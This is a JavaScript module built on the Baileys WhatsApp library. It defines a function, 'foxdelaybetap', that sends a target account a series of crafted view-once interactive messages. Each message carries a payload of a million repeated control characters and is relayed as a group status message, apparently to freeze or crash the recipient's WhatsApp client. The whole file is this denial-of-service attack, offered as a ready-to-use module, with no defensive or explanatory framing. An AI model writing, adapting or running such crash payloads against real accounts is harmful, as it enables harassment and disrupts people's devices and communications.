'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

async function foxdelaybetap(foxspam, target) {
    const type = ["galaxy_message", "call_permission_request", "address_message", "payment_method", "mpm"];
    
    for (const x of type) {
        const enty = Math.floor(Math.random() * type.length);
        const msg = generateWAMessageFromContent(
            target,
            {
                viewOnceMessage: {
                    message: {
                        interactiveResponseMessage: {
                            body: {
                                text: "\u0003",
                                format: "DEFAULT"
                            },
                            nativeFlowResponseMessage: {
                                name: x,
                                paramsJson: "\x10".repeat(1000000),
                                version: 3
                            },
                            entryPointConversionSource: type[enty]
                        }
                    }
                }
            },
            {
                participant: { jid: target }
            }
        );
        
        await foxspam.relayMessage(
            target,
            {
                groupStatusMessageV2: {
                    message: msg.message
                }
            },
            {
                messageId: msg.key.id,
                participant: { jid: target }
            }
        );
        
        await new Promise(resolve => setTimeout(resolve, 1000));
    }
}

module.exports = { foxdelaybetap: foxdelaybetap };
